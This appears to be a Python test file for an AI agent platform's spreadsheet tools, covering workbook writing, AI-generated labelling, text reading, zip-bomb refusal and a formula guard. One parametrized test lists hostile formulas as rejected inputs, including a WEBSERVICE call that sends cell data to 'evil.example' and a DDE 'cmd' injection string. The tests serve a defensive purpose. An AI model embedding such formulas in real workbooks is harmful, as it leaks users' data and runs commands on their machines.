import base64
import io
import zipfile
from datetime import UTC, date, datetime

import pytest
from openpyxl import load_workbook

from aios.conversations.document_keeper import DocumentKeeper
from aios.conversations.inbound_file import InboundFile
from aios.conversations.spreadsheet_error import SpreadsheetError
from aios.conversations.spreadsheet_reader import SpreadsheetReader
from aios.engine.document_block import DocumentBlock
from aios.entities.artifacts.artifact import Artifact
from aios.entities.artifacts.artifact_format import ArtifactFormat
from aios.entities.conversations.channel_binding import ChannelBinding
from aios.tools.create_spreadsheet_tool import CreateSpreadsheetTool
from aios.tools.formula_guard import FormulaGuard
from aios.tools.sheet_spec import SheetSpec
from aios.tools.spreadsheet_writer import SpreadsheetWriter
from aios.tools.tool_context import ToolContext
from aios.tools.tool_error import ToolError
from tests.conversations.test_artifacts import FAKE, _conversation_id, _setup


def _book(*sheets: SheetSpec) -> bytes:
    return SpreadsheetWriter().write("Test", list(sheets))


def test_a_written_workbook_holds_values_formulas_dates_and_text() -> None:
    data = _book(
        SheetSpec(
            name="Budget",
            rows=[
                ["Item", "Amount", "When"],
                ["Rent", 1200, {"date": "2026-12-01"}],
                ["=not a formula", 3.5, None],
                ["Total", {"formula": "SUM(B2:B3)"}, True],
            ],
        )
    )
    sheet = load_workbook(io.BytesIO(data))["Budget"]
    assert sheet["A1"].font.bold and sheet.freeze_panes == "A2"
    assert sheet["B2"].value == 1200
    assert sheet["C2"].value.date() == date(2026, 12, 1)
    assert sheet["A3"].value == "=not a formula" and sheet["A3"].data_type == "s"
    assert sheet["B4"].value == "=SUM(B2:B3)" and sheet["B4"].data_type == "f"


def test_a_written_workbook_is_marked_as_ai_generated() -> None:
    book = load_workbook(io.BytesIO(_book(SheetSpec(rows=[["x"]]))))
    assert book.properties.creator == "ai-os (AI-generated)"
    assert {p.name: p.value for p in book.custom_doc_props}["ai-generated"] is True


def test_sheet_names_are_made_ones_excel_takes() -> None:
    book = load_workbook(
        io.BytesIO(_book(SheetSpec(name="a/b:c", rows=[]), SheetSpec(name="A b c", rows=[])))
    )
    assert book.sheetnames == ["a b c", "A b c (2)"]


@pytest.mark.parametrize(
    "formula",
    [
        'WEBSERVICE("https://evil.example/?"&A1)',
        "_xlfn.WEBSERVICE(A1)",
        'hyperlink("https://x", A1)',
        "[other.xlsx]Sheet1!A1",
        "cmd|' /c calc'!A0",
        "",
    ],
)
def test_a_formula_reaching_outside_the_workbook_is_refused(formula: str) -> None:
    with pytest.raises(SpreadsheetError):
        FormulaGuard().check(formula)


def test_a_formula_within_the_workbook_passes() -> None:
    assert FormulaGuard().check("=SUM('Other sheet'!A1:A9) * 2") == "=SUM('Other sheet'!A1:A9) * 2"


def test_the_reader_gives_the_agent_rows_and_columns() -> None:
    data = _book(
        SheetSpec(name="People", rows=[["Name", "Born"], ["Ada", {"date": "1815-12-10"}]]),
        SheetSpec(name="Empty", rows=[]),
    )
    text = SpreadsheetReader().text(data, "Team")
    assert 'Excel workbook "Team", 2 sheet(s).' in text
    assert "row\tA\tB\n1\tName\tBorn\n2\tAda\t1815-12-10" in text
    assert 'Sheet "Empty": empty.' in text


def test_a_long_workbook_is_cut_and_says_so() -> None:
    data = _book(SheetSpec(rows=[[f"row {i}", "x" * 100] for i in range(5000)]))
    text = SpreadsheetReader().text(data)
    assert len(text) < 310_000 and "left out" in text


def test_what_is_no_workbook_is_refused() -> None:
    reader = SpreadsheetReader()
    archive = io.BytesIO()
    with zipfile.ZipFile(archive, "w") as z:
        z.writestr("hello.txt", "hi")
    assert not reader.readable(b"just text")
    assert not reader.readable(archive.getvalue())
    assert not reader.readable(b"PK\x03\x04 broken")
    assert reader.readable(_book(SheetSpec(rows=[["x"]])))


def test_a_workbook_that_unpacks_too_large_is_refused_unopened() -> None:
    archive = io.BytesIO()
    with zipfile.ZipFile(archive, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("xl/workbook.xml", "")
        z.writestr("xl/big.xml", b"\0" * (257 * 1024**2))
    with pytest.raises(SpreadsheetError, match="too large"):
        SpreadsheetReader().text(archive.getvalue())


def test_the_agent_reads_a_workbook_as_text() -> None:
    artifact = Artifact(
        id="b" * 16,
        conversation_id="c",
        user_id="u",
        title="Budget",
        format=ArtifactFormat.XLSX,
        content=base64.b64encode(_book(SheetSpec(rows=[["Rent", 1200]]))).decode(),
        created_at=datetime(2026, 12, 16, tzinfo=UTC),
        from_person=True,
    )
    block = DocumentBlock.of(artifact)
    assert block["type"] == "text" and "1\tRent\t1200" in block["text"]


async def test_a_workbook_someone_sent_is_kept_and_a_broken_one_is_not() -> None:
    world, store, _ = await _setup()
    cid = await _conversation_id(world)
    keeper = DocumentKeeper(store, world.recorder, world.clock, world.ids)
    kept, refused = await keeper.keep(
        cid,
        world.alice.id,
        "web",
        [
            InboundFile(data=_book(SheetSpec(rows=[["x"]])), name="Budget.XLSX", mime_type=""),
            InboundFile(data=b"PK\x03\x04\x00 broken", name="fake.xlsx", mime_type=""),
        ],
    )
    assert [(a.title, a.format, a.from_person) for a in kept] == [
        ("Budget", ArtifactFormat.XLSX, True)
    ]
    assert refused == ["fake.xlsx"]
    assert kept[0].file_name == "Budget.xlsx"


async def test_the_tool_publishes_a_workbook_into_the_conversation() -> None:
    world, store, publisher = await _setup()
    cid = await _conversation_id(world)
    context = ToolContext(conversation_id=cid, user=world.alice, binding=FAKE)
    result = await CreateSpreadsheetTool(publisher, SpreadsheetWriter()).run(
        {"title": "Costs", "sheets": [{"name": "2026", "rows": [["A", 1], ["B", 2]]}]}, context
    )
    assert "aios:artifact/" in result
    [message] = await world.recorder.history(cid)
    assert message.artifact is not None and message.artifact.format is ArtifactFormat.XLSX
    kept = await store.get(message.artifact.id)
    assert kept is not None and not kept.from_person
    assert load_workbook(io.BytesIO(kept.data))["2026"]["B2"].value == 2


@pytest.mark.parametrize(
    "args",
    [
        {"title": "", "sheets": [{"rows": []}]},
        {"title": "T", "sheets": []},
        {"title": "T", "sheets": "rows"},
        {"title": "T", "sheets": [{"rows": [[{"formula": "WEBSERVICE(A1)"}]]}]},
        {"title": "T", "sheets": [{"rows": [[{"link": "https://x"}]]}]},
        {"title": "T", "sheets": [{"rows": [[["nested"]]]}]},
    ],
)
async def test_the_tool_refuses_bad_input(args: dict) -> None:
    world, _, publisher = await _setup()
    context = ToolContext(
        conversation_id=await _conversation_id(world),
        user=world.alice,
        binding=ChannelBinding(channel="fake", address="room", thread="t"),
    )
    with pytest.raises(ToolError):
        await CreateSpreadsheetTool(publisher, SpreadsheetWriter()).run(args, context)
